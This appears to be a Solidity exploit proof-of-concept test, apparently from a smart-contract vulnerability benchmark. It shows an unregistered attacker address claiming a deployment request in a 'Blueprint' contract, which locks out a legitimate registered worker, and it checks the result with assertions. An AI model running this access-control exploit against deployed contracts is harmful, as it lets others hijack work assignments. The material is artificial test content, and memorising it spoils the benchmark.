// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L06_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xBEEF);
    address internal constant LEGIT_WORKER = address(0xCAFE);

    function _createRequest(bytes32 pid) internal returns (bytes32) {
        return blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server.example");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        bytes32 project1 = bytes32(uint256(1));
        bytes32 project2 = bytes32(uint256(2));

        bytes32 request1 = _createRequest(project1);
        bytes32 request2 = _createRequest(project2);

        vm.prank(LEGIT_WORKER);
        blueprint.setWorkerPublicKey(hex"1234");

        // Before the attack, a legitimate registered worker can claim a fresh request.
        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe(
            "legitWorkerSubmitDeploymentRequest",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (project2, request2))
        );
        assertTrue(okBefore, "legitimate worker could not claim before attack");

        // Unregistered attacker claims the other fresh request first.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(project1, request1);

        (BlueprintCore.Status status, address assignedWorker) =
            blueprint.requestDeploymentStatus(request1);
        assertEq(uint256(status), uint256(BlueprintCore.Status.Pickup), "attacker did not claim request");
        assertEq(assignedWorker, ATTACKER, "attacker not assigned as worker");

        // After the attack, the legitimate worker cannot claim the fresh request.
        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe(
            "legitWorkerSubmitDeploymentRequest",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (project1, request1))
        );
        assertFalse(okAfter, "legitimate worker was still able to claim attacked request");
    }
}
